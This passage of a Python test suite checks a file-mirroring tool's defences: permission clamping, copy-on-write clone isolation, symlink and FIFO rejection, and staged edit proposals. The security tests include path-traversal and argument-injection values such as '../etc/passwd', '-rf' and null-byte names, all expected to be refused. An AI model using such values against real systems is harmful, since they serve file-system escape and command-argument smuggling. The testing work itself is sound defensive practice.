            self.assertEqual(by_rel["scripts/wide.sh"].file_mode, 0o755)
            self.assertEqual(by_rel["bin/new-shebang-cli"].file_mode, 0o755)
            self.assertEqual(by_rel["bin/new-exec-tool"].file_mode, 0o755)
            self.assertEqual(by_rel["docs/notes.md"].file_mode, 0o644)
            self.assertEqual(by_rel["pkg/helper.py"].file_mode, 0o644)

            apply_res = apply_mirror_diff(cfg)
            self.assertEqual(len(apply_res.conflict_files), 0)
            self.assertEqual(len(apply_res.applied_files), 9)

            self.assertEqual(stat.S_IMODE(os.lstat(hook_src).st_mode), 0o755)
            self.assertEqual(stat.S_IMODE(os.lstat(owner_exec_src).st_mode), 0o700)
            self.assertEqual(stat.S_IMODE(os.lstat(private_cfg_src).st_mode), 0o600)
            self.assertEqual(stat.S_IMODE(os.lstat(normal_doc_src).st_mode), 0o644)
            # Overbroad 0o777 clamped safely to 0o755 (never widens beyond 0o755).
            self.assertEqual(stat.S_IMODE(os.lstat(overbroad_src).st_mode), 0o755)

            self.assertEqual(stat.S_IMODE(os.lstat(src / "bin" / "new-shebang-cli").st_mode), 0o755)
            self.assertEqual(stat.S_IMODE(os.lstat(src / "bin" / "new-exec-tool").st_mode), 0o755)
            self.assertEqual(stat.S_IMODE(os.lstat(src / "docs" / "notes.md").st_mode), 0o644)
            self.assertEqual(stat.S_IMODE(os.lstat(src / "pkg" / "helper.py").st_mode), 0o644)

            # Setuid/setgid/sticky bits are always stripped by _sanitize_file_mode.
            self.assertEqual(masked_mirror._sanitize_file_mode(0o4755), 0o755)
            self.assertEqual(masked_mirror._sanitize_file_mode(0o2750), 0o750)
            self.assertEqual(masked_mirror._sanitize_file_mode(0o1644), 0o644)
            self.assertEqual(masked_mirror._sanitize_file_mode(0o7777), 0o755)

    def test_sync_preserves_owner_exec_0700_and_partial_apply_resync_keeps_0700(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mir-exec-0700-") as td:
            root = Path(td).resolve()
            src = root / "src"
            mir = root / "mir"
            state = root / "state"

            hook_src = src / "bin" / "agent-route-hook"
            doc_src = src / "docs" / "readme.md"
            self._write_with_mode(hook_src, b"#!/usr/bin/env sh\necho v1\n", 0o755)
            self._write_with_mode(doc_src, b"# Readme v1\n", 0o644)

            cfg = ProjectMirrorConfig(
                project_id="exec-0700-test",
                source_root=src,
                mirror_root=mir,
                state_dir=state,
                profile="code",
            )
            sync_project_mirror(cfg)

            mir_hook = mir / "bin" / "agent-route-hook"
            mir_doc = mir / "docs" / "readme.md"
            # Owner-executable source becomes strictly 0o700 in mirror (zero group/other bits);
            # non-executable source stays strictly 0o600.
            self.assertEqual(stat.S_IMODE(os.lstat(mir_hook).st_mode), 0o700)
            self.assertEqual(stat.S_IMODE(os.lstat(mir_doc).st_mode), 0o600)

            # Edit both files in mirror, then partially apply ONLY the hook to trigger partial resync.
            mir_hook.write_text("#!/usr/bin/env sh\necho v2\n", encoding="utf-8")
            mir_doc.write_text("# Readme v2\n", encoding="utf-8")

            partial_res = apply_mirror_diff(cfg, selected_paths=["bin/agent-route-hook"])
            self.assertEqual(partial_res.applied_files, ("bin/agent-route-hook",))
            self.assertEqual(partial_res.skipped_files, ("docs/readme.md",))
            # Real source keeps 0o755 and partially resynced mirror file keeps strict 0o700.
            self.assertEqual(stat.S_IMODE(os.lstat(hook_src).st_mode), 0o755)
            self.assertEqual(stat.S_IMODE(os.lstat(mir_hook).st_mode), 0o700)
            self.assertEqual(stat.S_IMODE(os.lstat(mir_doc).st_mode), 0o600)

    def test_incremental_sync_self_heals_legacy_0600_mirror_file_to_0700(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mir-self-heal-") as td:
            root = Path(td).resolve()
            src = root / "src"
            mir = root / "mir"
            state = root / "state"

            hook_src = src / "bin" / "agent-route-hook"
            doc_src = src / "docs" / "readme.md"
            self._write_with_mode(hook_src, b"#!/usr/bin/env sh\necho ok\n", 0o755)
            self._write_with_mode(doc_src, b"# Readme\n", 0o644)

            cfg = ProjectMirrorConfig(
                project_id="self-heal-test",
                source_root=src,
                mirror_root=mir,
                state_dir=state,
                profile="code",
            )
            sync_project_mirror(cfg)

            mir_hook = mir / "bin" / "agent-route-hook"
            mir_doc = mir / "docs" / "readme.md"
            self.assertEqual(stat.S_IMODE(os.lstat(mir_hook).st_mode), 0o700)

            # Simulate a legacy mirror where the 0o755 script was committed and stored as 0o600
            # while source mtime/size remain identical to the manifest.
            masked_mirror._fchmod_regular_file_nofollow(mir_hook, 0o600, label="legacy mirror hook")
            masked_mirror._run_git(mir, ["add", "bin/agent-route-hook"])
            masked_mirror._run_git(mir, ["commit", "-m", "legacy-0600-mode", "--no-verify"])
            store = ProjectPseudonymStore.load(state, project_id="self-heal-test")
            store.base_commit_sha = masked_mirror._git_head_sha(mir)
            store.save()
            self.assertEqual(stat.S_IMODE(os.lstat(mir_hook).st_mode), 0o600)

            # Incremental sync must self-heal 0o600 -> 0o700 via O_NOFOLLOW + fchmod without force_full.
            heal_res = sync_project_mirror(cfg, force_full=False)
            self.assertEqual(stat.S_IMODE(os.lstat(mir_hook).st_mode), 0o700)
            self.assertEqual(stat.S_IMODE(os.lstat(mir_doc).st_mode), 0o600)
            self.assertEqual(heal_res.synced_files, 1)
            self.assertEqual(heal_res.unchanged_files, 1)
            self.assertTrue(heal_res.committed)

            # Subsequent incremental sync is a clean no-op.
            noop_res = sync_project_mirror(cfg, force_full=False)
            self.assertEqual(noop_res.synced_files, 0)
            self.assertEqual(noop_res.unchanged_files, 2)
            self.assertFalse(noop_res.committed)

            # Removing +x on source without changing mtime/size self-heals mirror back to 0o600.
            self._fchmod_existing(hook_src, 0o644)
            self.assertEqual(stat.S_IMODE(os.lstat(hook_src).st_mode), 0o644)
            downgrade_res = sync_project_mirror(cfg, force_full=False)
            self.assertEqual(stat.S_IMODE(os.lstat(mir_hook).st_mode), 0o600)
            self.assertEqual(downgrade_res.synced_files, 1)
            self.assertTrue(downgrade_res.committed)

    def test_mode_only_mirror_change_on_already_executable_source_produces_no_diff(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mir-noop-mode-") as td:
            root = Path(td).resolve()
            src = root / "src"
            mir = root / "mir"
            state = root / "state"
            proposals_dir = root / "proposals"

            hook_src = src / "bin" / "agent-route-hook"
            self._write_with_mode(hook_src, b"#!/usr/bin/env sh\necho hook\n", 0o755)

            cfg = ProjectMirrorConfig(
                project_id="noop-mode-test",
                source_root=src,
                mirror_root=mir,
                state_dir=state,
                profile="code",
            )
            sync_project_mirror(cfg)

            mir_hook = mir / "bin" / "agent-route-hook"
            # Simulate a legacy mirror commit recorded as 100644 (0o600), then a sandboxed agent
            # runs `chmod +x` (0o600 -> 0o700) with zero content changes.
            masked_mirror._fchmod_regular_file_nofollow(mir_hook, 0o600, label="legacy mirror hook")
            masked_mirror._run_git(mir, ["add", "bin/agent-route-hook"])
            masked_mirror._run_git(mir, ["commit", "-m", "legacy-0600-base", "--no-verify"])
            store = ProjectPseudonymStore.load(state, project_id="noop-mode-test")
            store.base_commit_sha = masked_mirror._git_head_sha(mir)
            store.save()

            masked_mirror._fchmod_regular_file_nofollow(mir_hook, 0o700, label="sandbox chmod +x")
            # Confirm git itself sees a mode-only modification against base_commit_sha.
            raw_changes = masked_mirror._collect_mirror_changes(mir, store.base_commit_sha or "mirror-base")
            self.assertEqual(raw_changes, [("modified", "bin/agent-route-hook")])

            # inspect_mirror_diff must skip this 0-line, 0-mode-change pure no-op.
            report = inspect_mirror_diff(cfg)
            self.assertEqual(report.files, ())

            # Staging must also return None instead of creating a spurious empty proposal.
            proposal_store = StagedProposalStore(proposals_dir)
            staged = stage_mirror_diff_as_proposal(
                {"noop-mode-test": cfg},
                store=proposal_store,
            )
            self.assertIsNone(staged)

            # A real content edit on top of the mode change is still reported normally.
            mir_hook.write_text("#!/usr/bin/env sh\necho hook-v2\n", encoding="utf-8")
            report_with_edit = inspect_mirror_diff(cfg)
            self.assertEqual(len(report_with_edit.files), 1)
            self.assertEqual(report_with_edit.files[0].real_relpath, "bin/agent-route-hook")
            self.assertEqual(report_with_edit.files[0].file_mode, 0o755)
            self.assertIn("echo hook-v2", report_with_edit.files[0].unified_diff)

    def test_fchmod_regular_file_nofollow_security_and_owner_only_cap(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mir-fchmod-sec-") as td:
            root = Path(td).resolve()

            # 1. Strict <= 0o700 owner-only cap (zero group/other/special bits ever).
            target = root / "regular.sh"
            self._write_with_mode(target, b"#!/usr/bin/env sh\necho ok\n", 0o600)
            for requested_mode, expected_mode in (
                (0o755, 0o700),
                (0o644, 0o600),
                (0o4777, 0o700),
                (0o2644, 0o600),
                (0o0077, 0o600),
            ):
                masked_mirror._fchmod_regular_file_nofollow(
                    target,
                    requested_mode,
                    label="regular file",
                )
                actual_mode = stat.S_IMODE(os.lstat(target).st_mode)
                self.assertEqual(actual_mode, expected_mode)
                self.assertEqual(actual_mode & 0o7077, 0)

            # 2. Immediate FIFO rejection without blocking (O_NONBLOCK).
            if hasattr(os, "mkfifo"):
                fifo_path = root / "named.fifo"
                os.mkfifo(fifo_path, 0o600)
                started = time.monotonic()
                with self.assertRaises(MirrorSecurityError):
                    masked_mirror._fchmod_regular_file_nofollow(
                        fifo_path,
                        0o700,
                        label="fifo",
                    )
                self.assertLess(time.monotonic() - started, 2.0)
                self.assertEqual(stat.S_IMODE(os.lstat(fifo_path).st_mode), 0o600)

            # 3. Leaf symlink rejection (real target mode stays untouched).
            real_file = root / "real.txt"
            self._write_with_mode(real_file, b"secret\n", 0o600)
            leaf_link = root / "leaf_link.txt"
            leaf_link.symlink_to(real_file)
            with self.assertRaises(MirrorSecurityError):
                masked_mirror._fchmod_regular_file_nofollow(
                    leaf_link,
                    0o700,
                    label="leaf symlink",
                )
            self.assertEqual(stat.S_IMODE(os.lstat(real_file).st_mode), 0o600)

            # 4. Parent directory symlink rejection (nested target stays untouched).
            real_dir = root / "real_dir"
            real_dir.mkdir(mode=0o700)
            nested_file = real_dir / "inside.txt"
            self._write_with_mode(nested_file, b"nested\n", 0o600)
            dir_link = root / "dir_link"
            dir_link.symlink_to(real_dir)
            with self.assertRaises(MirrorSecurityError):
                masked_mirror._fchmod_regular_file_nofollow(
                    dir_link / "inside.txt",
                    0o700,
                    label="parent symlink",
                )
            self.assertEqual(stat.S_IMODE(os.lstat(nested_file).st_mode), 0o600)

            # 5. Directory rejection (directory mode stays untouched).
            subdir = root / "subdir"
            subdir.mkdir(mode=0o700)
            with self.assertRaises(MirrorSecurityError):
                masked_mirror._fchmod_regular_file_nofollow(
                    subdir,
                    0o600,
                    label="directory",
                )
            self.assertEqual(stat.S_IMODE(os.lstat(subdir).st_mode), 0o700)


class CowMirrorCloneTests(unittest.TestCase):
    """Verify `create_cow_mirror_clone` isolation, cleanup, security rejections, and stale sweep."""

    def test_cow_clone_isolates_edits_preserves_git_and_cleans_up(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mir-cow-") as td:
            root = Path(td).resolve()
            src = root / "src"
            mir = root / "mir"
            state = root / "state"
            clones = root / "clones"
            src.mkdir()
            (src / "app.py").write_text("VALUE = 1\n", encoding="utf-8")

            cfg = ProjectMirrorConfig(
                project_id="cow-iso",
                source_root=src,
                mirror_root=mir,
                state_dir=state,
                profile="code",
            )
            sync_project_mirror(cfg)

            captured_clone_path: Path | None = None
            with create_cow_mirror_clone(mir, clone_base_dir=clones, prefix="run-") as clone_dir:
                captured_clone_path = clone_dir
                self.assertTrue(clone_dir.is_dir())
                self.assertTrue((clone_dir / ".git").is_dir())
                self.assertEqual(stat.S_IMODE(os.lstat(clones).st_mode), 0o700)
                self.assertEqual(stat.S_IMODE(os.lstat(clone_dir).st_mode), 0o700)

                # Mutate clone only; canonical mirror must remain untouched.
                (clone_dir / "app.py").write_text("VALUE = 42\n", encoding="utf-8")
                (clone_dir / "added.py").write_text("NEW = True\n", encoding="utf-8")
                self.assertEqual((mir / "app.py").read_text(encoding="utf-8"), "VALUE = 1\n")
                self.assertFalse((mir / "added.py").exists())

                # inspect_mirror_diff works identically against the clone.
                clone_cfg = ProjectMirrorConfig(
                    project_id=cfg.project_id,
                    source_root=cfg.source_root,
                    mirror_root=clone_dir,
                    state_dir=cfg.state_dir,
                    profile=cfg.profile,
                )
                rep = inspect_mirror_diff(clone_cfg)
                self.assertEqual({f.real_relpath for f in rep.files}, {"app.py", "added.py"})

            assert captured_clone_path is not None
            self.assertFalse(captured_clone_path.exists())
            self.assertEqual((mir / "app.py").read_text(encoding="utf-8"), "VALUE = 1\n")

    def test_cow_clone_cleanup_on_exception_and_symlink_safety(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mir-cow-sec-") as td:
            root = Path(td).resolve()
            mir = root / "mir"
            clones = root / "clones"
            outside = root / "outside"
            mir.mkdir()
            outside.mkdir()
            (mir / "note.md").write_text("hello\n", encoding="utf-8")
            sentinel = outside / "keep.txt"
            sentinel.write_text("do-not-delete\n", encoding="utf-8")

            leaked_path: Path | None = None
            with self.assertRaises(RuntimeError):
                with create_cow_mirror_clone(mir, clone_base_dir=clones) as clone_dir:
                    leaked_path = clone_dir
                    # Create an adversarial symlink pointing outside the clone + a read-only subdir.
                    (clone_dir / "escape_link").symlink_to(outside)
                    ro_sub = clone_dir / "ro_sub"
                    ro_sub.mkdir()
                    (ro_sub / "inner.txt").write_text("x", encoding="utf-8")
                    fd = os.open(str(ro_sub), os.O_RDONLY)
                    try:
                        os.fchmod(fd, 0o500)
                    finally:
                        os.close(fd)
                    raise RuntimeError("simulated crash")

            assert leaked_path is not None
            self.assertFalse(leaked_path.exists())
            # Target outside clone MUST be completely untouched.
            self.assertTrue(sentinel.is_file())
            self.assertEqual(sentinel.read_text(encoding="utf-8"), "do-not-delete\n")

            # Fallback to shutil.copytree when cp fails.
            fake_fail = subprocess.CompletedProcess(args=["/bin/cp"], returncode=1, stdout="", stderr="ENOTSUP")
            with mock.patch("gateway.core.masked_mirror.subprocess.run", return_value=fake_fail):
                with create_cow_mirror_clone(mir, clone_base_dir=clones) as fb_clone:
                    self.assertEqual((fb_clone / "note.md").read_text(encoding="utf-8"), "hello\n")
                    self.assertEqual(stat.S_IMODE(os.lstat(fb_clone).st_mode), 0o700)

            # Reject unsafe prefixes (including leading dashes).
            for bad_prefix in ("", "../evil-", "a/b-", "a\\b-", "bad\x00-", ".", "..", "-rf", "-evil-", "--"):
                with self.assertRaises(MirrorSecurityError):
                    with create_cow_mirror_clone(mir, clone_base_dir=clones, prefix=bad_prefix):
                        pass

            # Reject cloning into mirror_root or a subdirectory of mirror_root.
            with self.assertRaises(MirrorSecurityError):
                with create_cow_mirror_clone(mir, clone_base_dir=mir):
                    pass
            with self.assertRaises(MirrorSecurityError):
                with create_cow_mirror_clone(mir, clone_base_dir=mir / "sub"):
                    pass

            # Reject symlink mirror_root and symlink inside mirror_root.
            mir_link = root / "mir_link"
            mir_link.symlink_to(mir)
            with self.assertRaises(MirrorSecurityError):
                with create_cow_mirror_clone(mir_link, clone_base_dir=clones):
                    pass

            (mir / "bad_inner_link").symlink_to(outside)
            with self.assertRaises(MirrorSecurityError):
                with create_cow_mirror_clone(mir, clone_base_dir=clones):
                    pass
            (mir / "bad_inner_link").unlink()

    def test_cow_clone_refreshes_mtime_so_active_clone_survives_stale_cleanup(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mir-cow-mtime-") as td:
            root = Path(td).resolve()
            mir = root / "mir"
            clones = root / "clones"
            mir.mkdir()
            (mir / "doc.md").write_text("active\n", encoding="utf-8")

            # Age mirror_root mtime by 2 days so naive cp -p / copytree would copy an old timestamp.
            two_days_ago = time.time() - (2 * 86400.0)
            os.utime(mir, (two_days_ago, two_days_ago))

            # Native cp path.
            with create_cow_mirror_clone(mir, clone_base_dir=clones, prefix="run-") as clone_dir:
                self.assertGreaterEqual(os.lstat(clone_dir).st_mtime, time.time() - 60.0)
                removed = cleanup_stale_cow_clones(clones, prefix="run-", max_age_seconds=3600.0)
                self.assertEqual(removed, 0)
                self.assertTrue(clone_dir.is_dir())
                self.assertEqual((clone_dir / "doc.md").read_text(encoding="utf-8"), "active\n")

            # shutil.copytree fallback path.
            fake_fail = subprocess.CompletedProcess(
                args=["/bin/cp"], returncode=1, stdout="", stderr="ENOTSUP"
            )
            with mock.patch("gateway.core.masked_mirror.subprocess.run", return_value=fake_fail):
                with create_cow_mirror_clone(mir, clone_base_dir=clones, prefix="run-") as fb_clone:
                    self.assertGreaterEqual(os.lstat(fb_clone).st_mtime, time.time() - 60.0)
                    removed = cleanup_stale_cow_clones(clones, prefix="run-", max_age_seconds=3600.0)
                    self.assertEqual(removed, 0)
                    self.assertTrue(fb_clone.is_dir())
                    self.assertEqual((fb_clone / "doc.md").read_text(encoding="utf-8"), "active\n")

    def test_cow_clone_fifo_rejection_cp_args_post_clone_symlink_and_uid_default_dir(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mir-cow-hardening-") as td:
            root = Path(td).resolve()
            mir = root / "mir"
            clones = root / "clones"
            outside = root / "outside"
            mir.mkdir()
            outside.mkdir()
            (mir / "doc.md").write_text("ok\n", encoding="utf-8")
            sentinel = outside / "keep.txt"
            sentinel.write_text("intact\n", encoding="utf-8")

            # FIFO inside mirror_root must be rejected before cloning.
            if hasattr(os, "mkfifo"):
                fifo_path = mir / "named.pipe"
                os.mkfifo(fifo_path)
                try:
                    with self.assertRaises(MirrorSecurityError):
                        with create_cow_mirror_clone(mir, clone_base_dir=clones):
                            pass
                finally:
                    fifo_path.unlink()

            # Verify cp receives "--" before path operands (and -cRp on macOS) and yields canonical absolute path.
            real_run = subprocess.run
            seen_cmds: list[list[str]] = []

            def _recording_run(cmd, *args, **kwargs):
                seen_cmds.append(list(cmd))
                return real_run(cmd, *args, **kwargs)

            with mock.patch("gateway.core.masked_mirror.subprocess.run", side_effect=_recording_run):
                with create_cow_mirror_clone(mir, clone_base_dir=clones, prefix="run-") as clone_dir:
                    self.assertTrue(clone_dir.is_absolute())
                    self.assertEqual(clone_dir, Path(os.path.realpath(str(clone_dir))))
            if seen_cmds:
                self.assertIn("--", seen_cmds[0])
                dash_idx = seen_cmds[0].index("--")
                self.assertEqual(len(seen_cmds[0]) - dash_idx - 1, 2)
                if sys.platform == "darwin":
                    self.assertEqual(seen_cmds[0][:3], ["/bin/cp", "-cRp", "--"])

            # Post-clone symlink TOCTOU check: if cp output contains a symlink, fail closed and clean up clone.
            injected_clone_paths: list[Path] = []

            def _inject_symlink_after_cp(cmd, *args, **kwargs):
                dst = Path(cmd[-1])
                injected_clone_paths.append(dst)
                shutil.copytree(cmd[-2], dst)
                (dst / "raced_link").symlink_to(outside)
                return subprocess.CompletedProcess(args=cmd, returncode=0, stdout="", stderr="")

            with mock.patch(
                "gateway.core.masked_mirror.subprocess.run", side_effect=_inject_symlink_after_cp
            ):
                with self.assertRaises(MirrorSecurityError):
                    with create_cow_mirror_clone(mir, clone_base_dir=clones, prefix="run-"):
                        pass
            if injected_clone_paths:
                self.assertFalse(injected_clone_paths[0].exists())
            self.assertEqual(sentinel.read_text(encoding="utf-8"), "intact\n")

            # Default clone_base_dir includes per-UID suffix when os.getuid is available.
            with create_cow_mirror_clone(mir, clone_base_dir=None, prefix="uidcheck-") as default_clone:
                if hasattr(os, "getuid"):
                    self.assertEqual(
                        default_clone.parent.name,
                        f"ai-privacy-kit-cow-clones-{os.getuid()}",
                    )

    def test_open_dir_nofollow_does_not_double_close_non_dir_fd(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mir-open-dir-") as td:
            root = Path(td).resolve()
            regular = root / "not_a_dir.txt"
            regular.write_text("x", encoding="utf-8")

            open_fds: set[int] = set()
            double_closed: list[int] = []
            real_open = os.open
            real_close = os.close

            def _tracking_open(*args, **kwargs) -> int:
                fd = real_open(*args, **kwargs)
                open_fds.add(fd)
                return fd

            def _tracking_close(fd: int) -> None:
                if fd not in open_fds:
                    double_closed.append(fd)
                else:
                    open_fds.remove(fd)
                real_close(fd)

            # Force os.O_DIRECTORY off so the fstat S_ISDIR guard executes.
            with mock.patch("os.open", side_effect=_tracking_open), mock.patch(
                "os.close", side_effect=_tracking_close
            ):
                with mock.patch.object(os, "O_DIRECTORY", 0, create=True):
                    with self.assertRaises(MirrorSecurityError):
                        masked_mirror._open_dir_nofollow(regular, label="test dir")
            self.assertEqual(double_closed, [])
            self.assertEqual(open_fds, set())

    def test_cleanup_stale_cow_clones_sweeps_only_aged_matching_dirs(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mir-cow-gc-") as td:
            root = Path(td).resolve()
            clones = root / "clones"
            outside = root / "outside"
            clones.mkdir()
            outside.mkdir()
            (outside / "safe.txt").write_text("safe", encoding="utf-8")

            stale_dir = clones / "mirror-run-old1"
            fresh_dir = clones / "mirror-run-new1"
            other_dir = clones / "unrelated-old"
            symlink_entry = clones / "mirror-run-link"

            stale_dir.mkdir()
            (stale_dir / "file.txt").write_text("stale", encoding="utf-8")
            fresh_dir.mkdir()
            (fresh_dir / "file.txt").write_text("fresh", encoding="utf-8")
            other_dir.mkdir()
            symlink_entry.symlink_to(outside)

            old_ts = 1_600_000_000
            os.utime(stale_dir, (old_ts, old_ts))
            os.utime(other_dir, (old_ts, old_ts))

            removed = cleanup_stale_cow_clones(clones, prefix="mirror-run-", max_age_seconds=3600.0)
            self.assertEqual(removed, 1)
            self.assertFalse(stale_dir.exists())
            self.assertTrue(fresh_dir.is_dir())
            self.assertTrue(other_dir.is_dir())
            self.assertTrue(symlink_entry.is_symlink())
            self.assertTrue((outside / "safe.txt").is_file())


class StagedProposalStoreAndWorkflowTests(unittest.TestCase):
    """Verify Option A per-thread `StagedProposalStore`, extraction, staging, apply, and re-overlay."""

    def test_proposal_store_roundtrip_permissions_traversal_and_gc(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mir-prop-store-") as td:
            root = Path(td).resolve()
            proposals_dir = root / "proposals"
            store = StagedProposalStore(proposals_dir)

            pid = generate_proposal_id()
            self.assertRegex(pid, r"^prop_[a-f0-9]{8}$")

            sf = StagedProposalFile(
                project_id="proj-alpha",
                real_relpath="bin/tool.sh",
                mirror_relpath="bin/tool.sh",
                action="added",
                status="ready",
                conflict_reason=None,
                added_lines=2,
                removed_lines=0,
                file_mode=0o755,
                diff_preview="+#!/usr/bin/env sh\n+echo hi\n",
                restored_content="#!/usr/bin/env sh\necho hi\n",
                masked_content="#!/usr/bin/env sh\necho hi\n",
                base_source_sha256=None,
            )
            prop = StagedProposal(
                proposal_id=pid,
                created_at="2026-12-24T10:00:00Z",
                project_ids=("proj-alpha",),
                files=(sf,),
            )

            saved_path = store.save(prop)
            self.assertEqual(stat.S_IMODE(os.lstat(proposals_dir).st_mode), 0o700)
            self.assertEqual(stat.S_IMODE(os.lstat(saved_path).st_mode), 0o600)

            # Metadata-only to_dict never exposes raw file contents.
            meta_json = json.dumps(prop.to_dict())
            self.assertNotIn("echo hi", meta_json)

            loaded = store.load(pid)
            self.assertEqual(loaded, prop)
            self.assertEqual(store.list_active(), [prop])

            # Non-existent valid ID returns None.
            self.assertIsNone(store.load("prop_00000000"))

            # Strict path-traversal and malformed proposal_id rejection.
            for bad_id in (
                "../etc/passwd",
                "prop_1234",
                "prop_ABCDEF12",
                "prop_12345678.json",
                "prop_12345678/x",
                "prop_12345678\x00",
                "other_12345678",
                "",
            ):
                with self.assertRaises(MirrorSecurityError):
                    store.load(bad_id)
                with self.assertRaises(MirrorSecurityError):
                    store.delete(bad_id)
                with self.assertRaises(MirrorSecurityError):
                    StagedProposal(
                        proposal_id=bad_id,
                        created_at="2026-12-24T10:00:00Z",
                        project_ids=("proj-alpha",),
                        files=(),
                    )

            # GC removes mtime-aged and created_at-aged proposals while preserving fresh ones.
            old_pid = "prop_deadbeef"
            old_prop = StagedProposal(
                proposal_id=old_pid,
                created_at="2020-01-01T00:00:00Z",
                project_ids=("proj-alpha",),
                files=(sf,),
            )
            old_path = store.save(old_prop)
            self.assertTrue(old_path.is_file())

            # Make `saved_path` explicitly fresh so only `old_prop` expires.
            fresh_prop = StagedProposal(
                proposal_id=pid,
                created_at=masked_mirror.utc_now_iso(),
                project_ids=("proj-alpha",),
                files=(sf,),
            )
            # Saving fresh_prop auto-runs gc_expired(7 days), which sweeps old_prop!
            store.save(fresh_prop)
            self.assertFalse(old_path.exists())
            self.assertIsNotNone(store.load(pid))

            # Explicit mtime aging + gc_expired.
            aged_pid = "prop_cafebabe"
            aged_prop = StagedProposal(
                proposal_id=aged_pid,
                created_at=masked_mirror.utc_now_iso(),
                project_ids=("proj-alpha",),
                files=(sf,),
            )
            aged_path = store.save(aged_prop)
            os.utime(aged_path, (1_600_000_000, 1_600_000_000))
            swept = store.gc_expired(max_age_seconds=3600.0)
            self.assertEqual(swept, 1)
            self.assertIsNone(store.load(aged_pid))
            self.assertIsNotNone(store.load(pid))

            # Delete removes proposal cleanly.
            self.assertTrue(store.delete(pid))
            self.assertFalse(store.delete(pid))
            self.assertEqual(store.list_active(), [])

    def test_extract_proposal_id_from_turns(self) -> None:
        turns = [
            {"role": "user", "content": "Please edit notes/a.md"},
            {"role": "assistant", "content": "Staged edits.\nProposal ID: `prop_1111aaaa`"},
            {"role": "user", "content": "Actually also update notes/b.md (ignore prop_00001111)"},
            {
                "role": "assistant",
                "content": [
                    {"type": "text", "text": "Updated staging.\nProposal ID: `prop_2222bbbb`"},
                ],
            },
            {"role": "user", "content": "Looks good, mention prop_9999ffff in a user turn"},
        ]
        # Explicit ID in latest_text wins over everything.
        self.assertEqual(
            extract_proposal_id_from_turns(turns, latest_text="apply prop_3333cccc"),
            "prop_3333cccc",
        )
        # Without explicit ID in latest_text, picks most recent assistant turn (ignoring user turn).
        self.assertEqual(
            extract_proposal_id_from_turns(turns, latest_text="apply"),
            "prop_2222bbbb",
        )
        # Inline proposal ID without label in assistant turn also matches.
        self.assertEqual(
            extract_proposal_id_from_turns(
                [{"role": "assistant", "content": "Ready to apply prop_abcdef01 when approved."}],
                latest_text="go ahead",
            ),
            "prop_abcdef01",
        )
        # Returns None if no proposal ID present anywhere.
        self.assertIsNone(
            extract_proposal_id_from_turns(
                [{"role": "assistant", "content": "No edits were made."}],
                latest_text="ok",
            )
        )
        # Case-insensitive label matches lowercase ID, but uppercase IDs and overlong/suffixed IDs are rejected.
        self.assertEqual(
            extract_proposal_id_from_turns(
                [{"role": "assistant", "content": "proposal id: `prop_abcdef12`"}],
                latest_text="",
            ),
            "prop_abcdef12",
        )
        for bad_text in (
            "Proposal ID: PROP_ABCDEF12",
            "Proposal ID: prop_ABCDEF12",
            "Proposal ID: prop_123456789999",
            "Proposal ID: `prop_123456789999`",
            "Proposal ID: prop_12345678_extra",
            "Proposal ID: `prop_12345678_extra`",
            "Inline PROP_ABCDEF12 or prop_123456789999 or prop_12345678_extra",
        ):
            self.assertIsNone(
                extract_proposal_id_from_turns(
                    [{"role": "assistant", "content": bad_text}],
                    latest_text="",
                ),
                msg=f"Should reject invalid proposal ID in {bad_text!r}",
            )

    def test_proposal_store_list_active_sorts_chronologically_with_fractional_seconds(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mir-prop-sort-") as td:
            root = Path(td).resolve()
            store = StagedProposalStore(root / "proposals")

            p_earlier = StagedProposal(
                proposal_id="prop_aaaaaaaa",
                created_at="2026-12-24T10:00:00Z",
                project_ids=("proj-alpha",),
                files=(),
            )
            p_later = StagedProposal(
                proposal_id="prop_bbbbbbbb",
                created_at="2026-12-24T10:00:00.999999Z",
                project_ids=("proj-alpha",),
                files=(),
            )
            p_tz_earlier = StagedProposal(
                proposal_id="prop_cccccccc",
                created_at="2026-12-24T11:59:59+02:00",
                project_ids=("proj-alpha",),
                files=(),
            )
            for prop in (p_earlier, p_later, p_tz_earlier):
                store.save(prop)

            ordered = [p.proposal_id for p in store.list_active()]
            self.assertEqual(ordered, ["prop_bbbbbbbb", "prop_aaaaaaaa", "prop_cccccccc"])

    def test_staged_proposal_refuses_null_restored_content_and_coerced_json_types(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mir-prop-null-") as td:
            root = Path(td).resolve()
            src = root / "src"
            mir = root / "mir"
            state = root / "state"
            proposals_dir = root / "proposals"
            (src / "notes").mkdir(parents=True)
            keep_file = src / "notes" / "keep.md"
            keep_file.write_text("original important data\n", encoding="utf-8")

            cfg = ProjectMirrorConfig(
                project_id="proj-null",
                source_root=src,
                mirror_root=mir,
                state_dir=state,
                profile="code",
            )
            sync_project_mirror(cfg)

            base_sha = masked_mirror.hashlib.sha256(b"original important data\n").hexdigest()
            null_prop = StagedProposal(
                proposal_id="prop_11223344",
                created_at=masked_mirror.utc_now_iso(),
                project_ids=(cfg.project_id,),
                files=(
                    StagedProposalFile(
                        project_id=cfg.project_id,
                        real_relpath="notes/keep.md",
                        mirror_relpath="notes/keep.md",
                        action="modified",
                        status="ready",
                        restored_content=None,
                        masked_content=None,
                        base_source_sha256=base_sha,
                    ),
                    StagedProposalFile(
                        project_id=cfg.project_id,
                        real_relpath="notes/new_null.md",
                        mirror_relpath="notes/new_null.md",
                        action="added",
                        status="ready",
                        restored_content=None,
                        masked_content=None,
                        base_source_sha256=None,
                    ),
                ),
            )

            for force in (False, True):
                res_map = apply_staged_proposal(null_prop, {cfg.project_id: cfg}, force_conflicts=force)
                res = res_map[cfg.project_id]
                self.assertEqual(res.applied_files, ())
                self.assertEqual(set(res.conflict_files), {"notes/keep.md", "notes/new_null.md"})
                # Real file MUST NOT be truncated and added file MUST NOT be created.
                self.assertEqual(keep_file.read_text(encoding="utf-8"), "original important data\n")
                self.assertFalse((src / "notes" / "new_null.md").exists())

            # Strict JSON type validation in StagedProposalFile.from_storage_dict and store.load.
            valid_record = {
